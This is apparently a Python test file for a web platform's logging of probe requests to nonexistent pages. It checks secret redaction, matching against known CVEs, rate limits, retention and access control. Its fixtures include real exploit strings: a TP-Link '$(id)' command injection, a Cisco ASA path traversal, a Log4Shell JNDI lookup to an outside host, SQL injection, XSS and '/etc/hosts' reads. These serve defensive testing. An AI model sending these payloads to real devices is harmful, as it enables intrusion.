#!/usr/bin/env -S python3 -X pycache_prefix=/dev/null/looking-glass-no-pycache
# SPDX-License-Identifier: AGPL-3.0-only
# SPDX-FileCopyrightText: the Looking Glass contributors
"""LG Activity: what followed the "?" of a request for a page that does not exist (activity_payload.py).
1 from the request to the page: a request through the application as Caddy hands it over, and the line Caddy writes of it, cut by the
  very filter deploy/caddy_front.sh writes into its settings; then the payload, the CSV, the published exploits and the abuse score
2 never kept: a page of ours, also with another method or a "/" more; a signed-in person; what did not come through Caddy; a body,
  a cookie, another header; demo mode; another answer than "no such page"
3 secrets taken out, also behind percent signs; ordinary attacks stay as they were sent
4 which entry it belongs to: by address, page and time; two at one moment are not told apart, and the answer says so
5 a flood: each most at its number, the rest counted and said; several workers at once
6 seven days, then gone from the file too; owner only; damaged lines; a reading that breaks off changes nothing
7 who may see it, each look written down; not in the backup, and no other module opens the file
In-process, on a temporary copy of the platform with made-up accounts: no server, no Caddy, no database.
Run: .venv/bin/python -B tests/check_activity_payload.py"""
import contextlib
import json
import multiprocessing
import os
import re
import shutil
import stat
import subprocess
import sys
import tempfile
import time

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import lg_inproc  # noqa: E402   (tests/lg_inproc.py)
ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
PLAT = lg_inproc.platform_copy("lg-test-activity-payload")
os.environ.setdefault("LG_QUIET", "1")
os.environ.setdefault("THREATMAP_SCHEDULE", "0")
os.environ.update(TRUST_PROXY="1", ACCESS_MODE="private", VIEWER_NETWORKS="192.0.2.0/24,198.51.100.0/24,2001:db8::/32")
import app as A  # noqa: E402
import activity as C  # noqa: E402
import activity_payload as P  # noqa: E402
import auth  # noqa: E402
import visitor_report as R  # noqa: E402
import visitors as V  # noqa: E402

checks, fails = 0, []
ONE, TWO = "192.0.2.10", "198.51.100.11"
UA = "lg-check-activity-payload"
NOW = time.time()
LUCI, TP_LINK = "/cgi-bin/luci/;stok=/locale", "form=country&operation=write&country=$(id)"
ASA, CISCO = "/+CSCOT+/translation-table", "type=mst&textdomain=/%2bCSCOE%2b/portal_inc.lua&default-language&lang=../"


def ok(label, cond, info=""):
    global checks
    checks += 1
    if not cond:
        fails.append(label)
    print(f"  {'ok  ' if cond else 'FAIL'} {label}" + (f"  [{str(info)[:400]}]" if info != "" and not cond else ""), flush=True)


def caddys_cut():
    """The filter of a request's address as deploy/caddy_front.sh writes it, as a function."""
    r = subprocess.run(["bash", os.path.join(ROOT, "deploy", "caddy_front.sh"), "render", "--domain", "lg.example.org", "--public-port", "443", "--backend-port", "5001"],
                       capture_output=True, text=True, timeout=30)
    found = re.search(r'request>uri regexp "(.+)" "\$\{1\}"', r.stdout)
    ok("Caddy's settings still cut at the \"?\"", found is not None, r.stderr[-300:])
    return lambda uri: re.sub(found[1], lambda m: m[1] or "", uri)


def line(uri, status, t, ip=ONE, took=0.004, method="GET"):
    """A line of Caddy's requests.log, with every field that is in it after the filter."""
    return json.dumps({"level": "info", "ts": t, "logger": "http.log.access.log0", "msg": "handled request",
                       "request": {"remote_ip": ip, "remote_port": "51000", "client_ip": ip, "proto": "HTTP/2.0", "method": method, "host": "lg.example.org", "uri": uri},
                       "bytes_read": 0, "duration": took, "size": 199, "status": status, "ua": "made-up/1", "tls_version": "tls1.3",
                       "tls_cipher": "TLS_AES_128_GCM_SHA256", "tls_proto": "h2"}) + "\n"


def event(t, ip=ONE, path="/x.php", status=302, ms=4.0):
    return V.Event(t, ip, "GET", path, status, ms, 1, "", "", "")


class Site:
    """The platform behind a stand-in for Caddy, which says who asked and writes the line."""

    def __init__(self, tmp):
        self.logs, self.cut = os.path.join(tmp, "log"), caddys_cut()
        os.makedirs(self.logs)
        self.seen = A.FEATURES["visitors"]["visitors"]
        self.seen.folder = self.logs
        self.file = os.path.join(tmp, P.FILE)

    def ask(self, uri, ip=ONE, client=None, method="GET", headers=None, **more):
        """(the status, when Caddy wrote its line)."""
        head = {"User-Agent": UA, "X-Forwarded-Proto": "https", "X-Forwarded-For": ip, **(headers or {})}
        start = time.time()
        r = (client or A.app.test_client()).open(uri, method=method, base_url="https://localhost", headers=head, environ_base={"REMOTE_ADDR": "127.0.0.1"}, **more)
        end = time.time()
        with open(os.path.join(self.logs, "requests.log"), "a", encoding="utf-8") as f:
            f.write(line(self.cut(uri), r.status_code, end, ip, end - start, method))
        time.sleep(0.05)                                         # so that no two of these are at one moment
        return r.status_code, end

    def kept(self):
        if not os.path.exists(self.file):
            return []
        with open(self.file, encoding="ascii") as f:
            return [json.loads(x) for x in f]

    def again(self):
        """The log is read anew."""
        self.seen.at = None
        return A.FEATURES["activity"]["activity"]


def whole_way(site):
    print("1. from the request to the page")
    status, at = site.ask(f"{LUCI}?{TP_LINK}")
    ok("a page that does not exist, nobody signed in: the sign-in stands in front of it", status == 302, status)
    site.ask(f"{ASA}?{CISCO}")
    site.ask(LUCI, ip=TWO)
    act = site.again()
    with open(os.path.join(site.logs, "requests.log"), encoding="utf-8") as f:
        text = f.read()
    ok("Caddy's log does not have it", "country" not in text and "textdomain" not in text and text.count("\n") == 3)
    row = act.payload(at, ONE)
    ok("the payload has what followed the \"?\", as text and as bytes, and no note", len(row) == 1 and row[0]["text"] == f"GET {LUCI}?{TP_LINK}" and bytes.fromhex(row[0]["hex"]).decode() == row[0]["text"]
       and (row[0]["note"], row[0]["maybe"]) == ("", []), row)
    ok("…so has the CSV", TP_LINK in act.csv(C.parse({}))[0].decode("utf-8-sig"))
    by = site.seen.read()["by"]
    ok("every reader of the log's entries has it as it was sent, without the \"?\"", [e.query for e in by[ONE]] == [TP_LINK, CISCO] and [e.query for e in by[TWO]] == [""], by)
    rows = R.rows([C.event(e) for es in by.values() for e in es], [ONE, TWO], lambda p: p if site.seen.exists(p) else "", lambda e: V.kind(e, site.seen.exists), V.tls_class)
    ok("the reports' patterns for TP-Link and Cisco find both parameters", [(r.cve, r.grade) for r in rows[ONE]] == [("CVE-2023-1389", R.MATCHES), ("CVE-2020-3452", R.MATCHES)], rows[ONE])
    ok("…and without them say no more than a likeness", rows[TWO][0].grade == R.LOOKS, rows[TWO])
    one, two = (act.profile(C.parse({"host": h}))[0] for h in (ONE, TWO))
    ok("the profile says so too", {(x["id"], x["grade"]) for x in one["exploits"]} == {("CVE-2023-1389", "matches"), ("CVE-2020-3452", "matches")}
       and [(x["id"], x["grade"]) for x in two["exploits"]] == [("CVE-2023-1389", "resembles")], (one["exploits"], two["exploits"]))
    ok("…and the abuse score counts it", one["score"] != two["score"], (one["score"], two["score"]))
    _s, at = site.ask("/long.php?q=" + "a" * 900)
    text = site.again().payload(at, ONE)[0]["text"]
    ok("at most 512 characters are kept and 200 shown", len(site.kept()[-1][3]) <= V.KEPT + 1 and text == "GET /long.php?q=" + "a" * (C.TEXT_SHOWN - 2) + "…", (len(site.kept()[-1][3]), text))
    _s, at = site.ask("/odd.php?q=<script>alert(1)</script>%0d%0a\u202e=HYPERLINK(1)")
    row = site.again().payload(at, ONE)[0]
    ok("a hostile text: plain, no character in it turns or breaks a line", re.search("(?:<|%3C)script", row["text"]) and "%0d%0a" in row["text"] and row["text"].replace("…", "").isascii() and row["text"].isprintable(), row)


def never(site, clients):
    print("2. never kept")
    n = len(site.kept())
    for what, uri, method in (("a page of ours", "/login?next=/x&q=1", "GET"), ("…asked with another method", "/api/activity?q=1", "GET"), ("…and another", "/login?q=1", "DELETE"),
                              ("…with a \"/\" more", "/login/?q=1", "GET"), ("…written with percent signs", "/%6cogin?q=1", "GET"), ("a page with a host in its address", "/api/host/192.0.2.77?q=1", "GET"),
                              ("a file of ours that is not there", "/static/none.js?q=1", "GET"), ("what browsers ask for by themselves", "/favicon.ico?q=1", "GET"),
                              ("a request without a \"?\"", "/none.php", "GET")):
        status, _at = site.ask(uri, method=method)
        ok(what, len(site.kept()) == n, (status, site.kept()[n:]))
    for role in ("admin", "auditor"):
        status, _at = site.ask("/none-at-all?q=typed", client=clients[role][0])
        ok(f"a signed-in person's typing error ({role})", len(site.kept()) == n and status in (403, 404), (status, site.kept()[n:]))
    site.ask("/none.php?q=1", ip="127.0.0.1")
    ok("a program on this computer", len(site.kept()) == n)
    status, _at = site.ask("/none.php?q=1", ip="203.0.113.9")
    ok("another answer than \"no such page\": refused by its network", status == 403 and len(site.kept()) == n, status)
    was, A.PUBLIC_DEMO = A.PUBLIC_DEMO, True
    try:
        site.ask("/none.php?q=1")
        ok("in demo mode", len(site.kept()) == n)
    finally:
        A.PUBLIC_DEMO = was
    site.ask("/none.php?q=1", method="POST", data="typed=in-the-form", headers={"Authorization": "Bearer in-the-header", "Cookie": "a=in-the-cookie", "Referer": "https://in.the.referer.example/"})
    new = site.kept()[n:]
    ok("of a form its address alone: no body, no cookie, no other header", len(new) == 1 and new[0][1:] == [ONE, "/none.php", "q=1"], new)
    site.ask("/none.php?q=2", headers={"X-Forwarded-For": f"{TWO}, {ONE}"})
    ok("the address is the one Caddy adds, not one the visitor wrote", site.kept()[-1][1] == ONE, site.kept()[-1])


def secrets():
    print("3. secrets")
    out = P.OUT
    for given, want in (
            ("user=a&password=hunter&x=1", f"user=a&password={out}&x=1"), ("api_key=hunter;Token=hunter", f"api_key={out};Token={out}"), ("code=hunter&session_id=2&PHPSESSID=3", f"code={out}&session_id={out}&PHPSESSID={out}"),
            ("p%61ssword=hunter", f"p%61ssword={out}"), ("%2570assword=hunter", f"%2570assword={out}"), ("user%5Bpassword%5D=hunter", f"user%5Bpassword%5D={out}"),
            ("next=%2Fx%3Ftoken%3Dhunter", f"next={out}"), ("a=1%26pwd%3Dhunter", f"a={out}"), ("token%3Dhunter", out), ("d={\"password\":\"hunter\"}", f"d={out}"),
            ("%25252525252570=hunter&otp=123", f"{out}&otp={out}"), ("country=$(id)&key=hunter", f"country=$(id)&key={out}")):
        ok(f"taken out of {given[:40]}", P.without_secrets(given) == want and "hunter" not in P.without_secrets(given), P.without_secrets(given))
    for given in (TP_LINK, CISCO, "a=${jndi:ldap://203.0.113.9/a}", "author=1", "q=keyword&keywords=x", "id=1+union+select+1", "cmd=cat%20/etc/hosts", "spin=1&pinned=2", "", "&&;=;", "-s", "%ADd+allow_url_include%3d1"):
        ok(f"left as it was: {given[:40]}", P.without_secrets(given) == given, P.without_secrets(given))
    begun = time.monotonic()
    for evil in ("password" * 5000, "key" + " " * 40000, "%25" * 20000, "&" * 40000, "code[" * 9000):
        P.without_secrets(evil)
    ok("no text keeps it busy", time.monotonic() - begun < 2, time.monotonic() - begun)


def pairs(tmp):
    print("4. which entry it belongs to")
    T = float(int(NOW) - 100)

    def joined(events, *notes):
        """[what each entry got], [what each unsure one could be]."""
        s = P.Store(tempfile.mkdtemp(dir=tmp))
        for t, path, query in notes:
            s.note(t, ONE, path, query)
        got = s.join({ONE: list(events)}, NOW)
        return [e.query for e in got["by"][ONE]], [sorted(v) for _k, v in sorted(got["unsure"].items())]
    ok("one of each", joined([event(T)], (T - 0.002, "/x.php", "a")) == (["a"], []))
    ok("three after each other: each its own", joined([event(T + i) for i in range(3)], *((T + i - 0.002, "/x.php", str(i)) for i in range(3))) == (["0", "1", "2"], []))
    ok("another page, or another moment: none", joined([event(T), event(T + 1, path="/y.php")], (T, "/z.php", "a"), (T + 5, "/x.php", "b"), (T - 5, "/x.php", "c")) == (["", ""], []))
    other = P.Store(tempfile.mkdtemp(dir=tmp))
    other.note(T, TWO, "/x.php", "a")
    ok("another address: none", other.join({ONE: [event(T)]}, NOW)["by"] == {ONE: [event(T)]})
    ok("a slow answer: anywhere in the time it took", joined([event(T, ms=3000.0)], (T - 2.9, "/x.php", "a")) == (["a"], []) and joined([event(T, ms=3000.0)], (T - 3.1, "/x.php", "a")) == ([""], []))
    ok(f"the tolerance is {P.TOLERANCE} s", joined([event(T, ms=0)], (T + 0.015, "/x.php", "a")) == (["a"], []) and joined([event(T, ms=0)], (T + 0.03, "/x.php", "a")) == ([""], []))
    both = [event(T, ms=50.0), event(T + 0.01, ms=50.0)]
    ok("two at one moment: neither gets one, both are named", joined(both, (T - 0.01, "/x.php", "a"), (T - 0.005, "/x.php", "b")) == (["", ""], [["a", "b"], ["a", "b"]]))
    ok("…also when only one of the two was kept", joined(both, (T - 0.01, "/x.php", "a")) == (["", ""], [["a"], ["a"]]))
    ok("a page written another way is the same page", joined([event(T, path="/a%2Fb.php")], (T, "/a/b.php", "a")) == (["a"], []))
    ok("an entry of another answer takes no part", joined([event(T), event(T, status=429, path="/x.php")], (T, "/x.php", "a")) == (["a", ""], []))
    b = {"unsure": {(ONE, T, "/x.php"): ["a", "b"]}, "not_kept": {int(T // 60): 7}}
    said = C.Activity._followed(b, C.event(event(T)))
    ok("the page says so and shows both", "cannot be told apart" in said["note"] and "One of these 2" in said["note"] and [m["text"] for m in said["maybe"]] == ["GET /x.php?a", "GET /x.php?b"], said)
    said = C.Activity._followed(b, C.event(event(T, path="/y.php")))
    ok("…and how many were not kept in that minute", "of 7 more" in said["note"] and said["maybe"] == [], said)


def _worker(folder, n):
    s = P.Store(folder)
    for i in range(20):
        s.note(NOW, f"198.51.100.{n}", f"/w{n}.php", f"i={i}&fill={'x' * 300}")


def flood(tmp):
    print("5. a flood")
    minute = float(int(NOW // 60) * 60)
    s = P.Store(tempfile.mkdtemp(dir=tmp))
    for i in range(100):
        s.note(minute + i / 100, f"2001:db8:0:1::{i + 1:x}", "/x.php", str(i))
    ok(f"one host, an IPv6 /64: {P.MINUTE_HOST} in a minute", len(s._rows(NOW + 60)[0]) == P.MINUTE_HOST)
    for i in range(200):
        s.note(minute + 2, f"192.0.2.{i + 1}", "/x.php", "a")
    s.tend(minute + 60)
    rows, _over = s._rows(NOW + 60)
    ok(f"all together: {P.MINUTE}, and one line says how many more", len(rows) == P.MINUTE + 1 and rows[-1] == [int(minute), 300 - P.MINUTE], (len(rows), rows[-1]))
    ok("…which the page gets", s.join({}, NOW + 60)["not_kept"] == {int(minute // 60): 300 - P.MINUTE})
    s.note(minute + 61, ONE, "/x.php", "a")
    ok("the next minute begins anew", s._rows(NOW + 120)[0][-1][1:] == [ONE, "/x.php", "a"])
    was, P.HOST_MOST = P.HOST_MOST, 1
    s.note(minute + 122, ONE, "/x.php", "b")
    P.HOST_MOST = was
    ok("one host has its most in the file too", s.more == 1 and s._rows(NOW + 180)[0][-1][3] == "a", s.more)
    size = os.path.getsize(s.path)
    ok("a file that is full takes nothing more", s._append([1.0, ONE, "/x.php", "c"], size) is False and os.path.getsize(s.path) == size)
    begun = time.monotonic()
    for i in range(5000):
        s.note(minute + 180, f"203.0.113.{i % 250 + 1}", "/x.php", "password=" + "a" * 500)
    ok("5,000 at once: soon counted, only the first are written", time.monotonic() - begun < 3 and s.more == 5000 - P.MINUTE, (time.monotonic() - begun, s.more))
    folder = tempfile.mkdtemp(dir=tmp)
    ps = [multiprocessing.get_context("fork").Process(target=_worker, args=(folder, n)) for n in range(1, 5)]
    for p in ps:
        p.start()
    for p in ps:
        p.join(60)
    rows, over = P.Store(folder)._rows(NOW + 1)
    ok("four workers at once: every line whole, none lost", (len(rows), over) == (80, 0) and len({(r[1], r[3]) for r in rows}) == 80, (len(rows), over))


def _breaks_off():
    yield "broken\n"
    raise OSError(5, "made up")


def seven_days(tmp):
    print("6. seven days")
    s, day = P.Store(tempfile.mkdtemp(dir=tmp)), 86400
    for age in (8 * day, 7 * day + 5, 6 * day, 60):
        s.note(NOW - age, ONE, "/x.php", f"age={age}")
    ok("the file is the owner's alone, its lock too", all(stat.S_IMODE(os.stat(p).st_mode) == 0o600 for p in (s.path, s.path + ".lock")))
    ok("what is older is not read", len(s._rows(NOW)[0]) == 2)
    s.tend(NOW)
    with open(s.path, encoding="ascii") as f:
        text = f.read()
    ok("…and is gone from the file, which stays the owner's alone", text.count("\n") == 2 and f"age={6 * day}" in text and f"age={8 * day}" not in text and stat.S_IMODE(os.stat(s.path).st_mode) == 0o600, text)
    s.tend(NOW + day - P.EVERY)
    with open(s.path, encoding="ascii") as f:
        ok("nothing gets older than that between two looks", f"age={6 * day}" not in f.read())
    with open(s.path, "a", encoding="ascii") as f:
        f.write('{"a":1}\n[1]\n[1.5,2,3,4]\nnull\nbroken\n' + "[" * 5000 + "\n")
    rows, over = s._rows(NOW + 1)
    ok("damaged lines are passed over", len(rows) == 1 and over == 6, (rows, over))
    s.tend(NOW + 1)
    ok("…and taken out, the good one stays", s._rows(NOW + 1) == (rows, 0))
    P.open = lambda *_a, **_k: contextlib.nullcontext(_breaks_off())      # in place of the built-in one, in that module alone
    try:
        s.tend(NOW + 1)
    finally:
        del P.open
    ok("a reading that breaks off: the file is not written over", s._rows(NOW + 1) == (rows, 0), s._rows(NOW + 1))
    os.unlink(s.path)
    os.symlink(os.path.join(tmp, "elsewhere"), s.path)
    try:
        s.note(NOW, ONE, "/x.php", "a")
    except OSError:
        pass
    ok("never written through a link", not os.path.exists(os.path.join(tmp, "elsewhere")))


def who(site, clients):
    print("7. who may see it")
    logged, t = [], site.ask("/who.php?q=seen")[1]
    site.again()
    A.AUTH["audit"].add = lambda ev, **k: logged.append((ev, k))
    for role, (client, csrf) in clients.items():
        for url, body in (("/api/activity/payload", {"t": t, "ip": ONE}), ("/api/activity/export.csv", {})):
            logged.clear()
            r = client.post(url, json=body, base_url="https://localhost", headers={"User-Agent": UA, "X-Forwarded-Proto": "https", "X-Forwarded-For": ONE, **({"X-CSRF-Token": csrf} if csrf else {})},
                            environ_base={"REMOTE_ADDR": "127.0.0.1"})
            has = "q=seen" in r.get_data(as_text=True)
            if role in ("admin", "auditor"):
                ok(f"{role}: {url}: shown, one entry, nothing of it in the entry", r.status_code == 200 and has and len(logged) == 1 and "q=seen" not in str(logged), (r.status_code, logged))
            else:
                ok(f"{role}: {url}: refused", r.status_code in (302, 401, 403) and not has, r.status_code)
    with open(os.path.join(ROOT, "manage", "backup.sh"), encoding="utf-8") as f:
        ok("the backup leaves the file out", '--exclude="$name/data/activity_payload.jsonl*"' in f.read())
    named, sender = [], ""
    for n in sorted(os.listdir(ROOT)):
        if n.endswith(".py"):
            with open(os.path.join(ROOT, n), encoding="utf-8") as f:
                text = f.read()
            named += [n] if "activity_payload.jsonl" in text else []
            sender = text if n == "evidence_send.py" else sender
    ok("no other module names it: no feed, no proof package; the sender only to find that it cannot open it", named == ["activity_payload.py", "evidence_send.py"] and only_a_wall(sender), named)
    ok("...a sender that reads it, or its list of closed files, is found", not any(only_a_wall(sender + more) for more in (
        '\nopen("data/activity_payload.jsonl")\n', "\nfor name in CLOSED:\n    open(name)\n")) and not only_a_wall(sender.replace("os.close(os.open(", "os.read(os.open(")))
    with open(os.path.join(ROOT, "deploy", "looking-glass-evidence.service.template"), encoding="utf-8") as f:
        unit = f.read()
    ok("...and its unit closes data/ but for the audit log and its archives", "InaccessiblePaths=-@PROJECT@/.env -@PROJECT@/data\n" in unit
       and set(re.findall(r"@PROJECT@/data/([^:\s]+)", unit)) == {"audit.log", "audit_archive"}, re.findall(r"@PROJECT@/data\S*", unit))


def only_a_wall(text):
    """evidence_send.py names the file in its first lines and in CLOSED, and walls() alone uses that list: it opens each to see that it
    cannot, reads nothing, and sends nothing when one opens."""
    walls = text.partition("\ndef walls(")[2].partition("\n\n\n")[0]
    return (text.count("activity_payload.jsonl") == 2 and text.partition('"""')[2].partition('"""')[0].count("activity_payload.jsonl") == 1
            and len(re.findall(r'^CLOSED = \(.*"data/activity_payload\.jsonl"\)', text, re.M)) == 1 and len(re.findall(r"\bCLOSED\b", text)) == 2
            and "for name in CLOSED:" in walls and walls.count("open(") == 1 and "os.close(os.open(os.path.join(base, name), " in walls and 'raise Stop("walls"' in walls)


def main():
    tmp = tempfile.mkdtemp(prefix="lg-activity-payload-")
    networks = C.offline_networks.of
    C.offline_networks.of = lambda ip: ("", "")
    try:
        hooks = A.app.after_request_funcs.get(None, [])          # joined already: its own file is left alone, this check's store takes its place
        hooks[:] = [f for f in hooks if f.__module__ != "activity_payload"]
        ctx = {**A.FEATURES["visitors"], "came": C.through_proxy, "public_demo": lambda: A.PUBLIC_DEMO, "data_dir": tmp, "serving": False}
        if "activity" in A.FEATURES:
            P.install(A.app, ctx)
        else:
            A.FEATURES["activity"] = C.install(A.app, {**ctx, **{k: A.AUTH[k] for k in ("audit", "csrf_ok", "has_perm", "fresh", "old_session")}, "host_ref": A.host_refs.mark,
                                                       "names": lambda: A.AUTH["users"].all()})
        if not auth.path_in("/api/activity", auth.AUDIT_PATHS):
            auth.AUDIT_PATHS += ("/api/activity", "/api/activity/")
        clients = lg_inproc.accounts(A, auth, tmp, "lg-test-payload", UA, lg_inproc.builtin_roles(auth))
        for s in A.AUTH["sessions"].s.values():                  # they signed in from there
            s["ip"] = ONE
        site = Site(tmp)
        whole_way(site)
        never(site, clients)
        secrets()
        pairs(tmp)
        flood(tmp)
        seven_days(tmp)
        who(site, clients)
    finally:
        C.offline_networks.of = networks
        shutil.rmtree(tmp, ignore_errors=True)


main()
print(f"\n{checks - len(fails)}/{checks} passed" + (f"; FAILED: {fails}" if fails else ""))
sys.exit(1 if fails else 0)
